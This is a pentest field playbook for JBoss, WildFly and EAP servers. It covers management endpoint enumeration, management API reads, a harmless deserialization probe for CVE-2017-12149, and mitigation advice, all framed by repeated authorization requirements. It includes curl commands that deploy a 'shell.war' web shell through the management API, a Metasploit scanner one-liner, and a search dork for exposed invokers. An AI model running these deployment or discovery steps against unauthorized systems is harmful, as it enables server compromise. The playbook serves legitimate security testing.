# JBoss Pentest Field Playbook

## Scope And Preconditions

| Item | Requirement |
|---|---|
| Authorization | Explicit written authorization before any active exploitation step |
| Access | Network reachability to HTTP/HTTPS ports (typically 8080, 8443, 9990, 8009, 1099) |
| Credentials | Optional; many steps work unauthenticated. Credentials unlock `/management` recursive read and deployment paths |
| Tooling | `curl`, `base64`, `python3` (for serial payload generation), `nuclei`, `msfconsole`, `searchsploit` |
| Red Hat advisories | Needed to confirm whether a given JBoss generation is affected before claiming a CVE |

Generations behave differently. Confirm generation and patch level from banners, `ServerInfo.jsp`, `/status?full=true`, and management API reads before selecting a check.

---

## 1. Management Endpoint Enumeration

**When to use:** First action on any host that answers as JBoss/WildFly/EAP, before assuming any endpoint is exploitable.

### Steps

1. Probe the common management paths. Availability varies by generation and configuration, so treat 404/403 as informative, not conclusive.
   ```
   /admin-console/
   /jmx-console/
   /management/
   /web-console/
   /web-console/ServerInfo.jsp
   /status?full=true
   ```
2. Probe legacy invoker servlets on AS 4.x–6.x era deployments.
   ```
   /web-console/Invoker
   /invoker/JMXInvokerServlet
   /restricted/JMXInvokerServlet
   /invoker/EJBInvokerServlet
   ```
3. Record HTTP status, redirect target, and `Server`/`X-Powered-By`/`JBoss-Version` headers for each path.
   ```bash
   for p in /admin-console/ /jmx-console/ /management/ /web-console/ /web-console/ServerInfo.jsp '/status?full=true' \
            /web-console/Invoker /invoker/JMXInvokerServlet /restricted/JMXInvokerServlet /invoker/EJBInvokerServlet; do
     printf '%-40s ' "$p"
     curl -sk -o /dev/null -w '%{http_code} %{redirect_url}\n' "http://target:8080$p"
   done
   ```
4. If a management UI loads, test authentication rather than trying a default password list. Enumerate version, enabled roles, and callable operations before any authenticated check.
5. Note that exposed invokers transport serialized invocations to MBeans and to EJB/JNDI services; an exposed or weakly protected invoker is a high-value finding on its own.

### Automate

```bash
msfconsole -q -x 'use auxiliary/scanner/http/jboss_vulnscan; set RHOSTS target; set RPORT 8080; run'
```

`clusterd` performs the same class of exposed-interface and known-deployment weakness checks. Use either against in-scope assets only.

---

## 2. WildFly / EAP HTTP Management API

**When to use:** Target listens on TCP 9990, or you found `/management` reachable.

### Preconditions

| Requirement | Detail |
|---|---|
| Port | 9990 is the default management interface port |
| Endpoint | `/management` (JSON API) and `/console` (HTML console) are separate |
| Auth | Digest by default on EAP/WildFly; HTTP 401 + `WWW-Authenticate: Digest` means auth is required, not that access is blocked |
| Role | `Monitor` allows read-only attribute reads; `Deployer`/`Administrator` permits deployment |

### Steps

1. Confirm reachability and challenge type.
   ```bash
   curl -i 'http://target:9990/management?operation=attribute&name=server-state'
   ```
2. Interpret the response:
   - `200` with JSON containing `server-state` → unauthenticated read succeeded.
   - `401` with `WWW-Authenticate: Digest` → authentication required; supply credentials.
   - `running` in the body confirms the instance is live.
3. With authorized credentials, inventory deployments, datasources, and configuration.
   ```bash
   curl --digest -u 'user:password' 'http://target:9990/management?recursive=true'
   ```
4. Do not infer deployment rights from a successful read. A `Monitor` role can read while `Deployer` can write. Verify the role list independently.
   ```bash
   curl --digest -u 'user:password' \
     'http://target:9990/management?operation=attribute&name=server-state'
   curl --digest -u 'user:password' \
     'http://target:9990/management?operation=attribute&name=core-service'
   ```
5. If a role with deployment permission is confirmed, a WAR can be pushed via HTTP POST. Treat this as an active change: only with explicit authorization.
   ```bash
   curl --digest -u 'user:password' -X POST \
     -F 'file=@shell.war' \
     'http://target:9990/management/add-content?path=/shell.war&name=shell.war'
   curl --digest -u 'user:password' -X POST \
     'http://target:9990/management?operation=deploy&name=shell.war'
   ```

---

## 3. Safe Detection Of Body-Deserializing Invokers (CVE-2017-12149)

**When to use:** Legacy JBoss AS 5.x/6.x host with any `/invoker/*` path present. Goal is to confirm deserialization without sending a gadget chain.

### Preconditions

| Requirement | Detail |
|---|---|
| Affected | JBoss AS 5.x / 6.x only. JBoss EAP 6 and EAP 7 do not ship the HTTP invoker — an endpoint there means something custom was deployed |
| Present | `http-invoker.sar` must be deployed; the read-only filter lives in it |
| Vuln | `HTTP Invoker ReadOnlyAccessFilter` deserializes the POST body without restricting classes |
| Not needed | No gadget chain required for the check itself |

### Steps

1. Generate a harmless serialized `java.util.ArrayList` payload.
   ```bash
   echo 'rO0ABXNyABNqYXZhLnV0aWwuQXJyYXlMaXN0eIHSHZnHYZ0DAAFJAARzaXpleHAAAAACdwQAAAACdAAJZWxlbWVudCAxdAAJZWxlbWVudCAyeA==' \
     | base64 -d > list.ser
   ```
2. POST it as `application/octet-stream` to each candidate path.
   ```bash
   for p in /invoker/JMXInvokerServlet/ /invoker/EJBInvokerServlet/ /invoker/readonly; do
     curl -s -i -X POST -H 'Content-Type: application/octet-stream' \
       --data-binary @list.ser "http://target:8080$p" \
       | grep -iE 'HTTP/|JBoss|ClassCastException'
   done
   ```
3. Interpret: `200` or `500` **and** a body containing both `JBoss` and `ClassCastException` means the server deserialized the object, then rejected its type. `400`/`404` means the path is absent or rejected earlier.

### Decision Table

| Response | Meaning |
|---|---|
| `200` + `JBoss` + `ClassCastException` | Vulnerable: body deserialized before type check |
| `500` + `JBoss` + `ClassCastException` | Vulnerable: error surfaced after deserialization |
| `400` / `404` / connection reset before body | Path absent or filter blocked earlier — not vulnerable on this path |

4. A positive result means a gadget-chain payload (e.g. from `ysoserial`) sent to the same path will be deserialized. Verify the detected product and version first; then escalate only under explicit authorization.
5. Validate with the nuclei template for CVE-2017-12149 or with `jexboss`, which identifies and validates several known JBoss and Java deserialization issues.

### Mitigation Guidance To Report

- Add a `<url-pattern>/*</url-pattern>` security constraint to the `web.xml` inside `http-invoker.sar`, or remove that SAR entirely.
- On EAP 6/7, confirm the HTTP invoker is not deployed at all.

---

## 4. Out-Of-Scope Leads

Search engines sometimes index management endpoints by mistake. For assets already inside the authorized scope, this query can point at hosts that were never meant to be public:

```
inurl:status EJBInvokerServlet
```

Treat any hit as a lead only. Confirm the host is in scope, then start again at Section 1.

---

## 5. Fast Triage Order

| Priority | Action | Signals |
|---|---|---|
| 1 | Port scan for 8080/8443/9990/8009/1099 | JBoss fingerprint in banner |
| 2 | Enumerate management paths (Section 1) | 200/401/403 on any admin path |
| 3 | If 9990 open: read `server-state` (Section 2) | JSON body vs Digest challenge |
| 4 | If legacy `/invoker/*` present: harmless POST (Section 3) | `ClassCastException` + `JBoss` |
| 5 | If credentials obtained: recursive read, then role check | Datasource list, deployment list |
| 6 | Only then: deployment / deserialization exploitation | Explicit authorization on file |
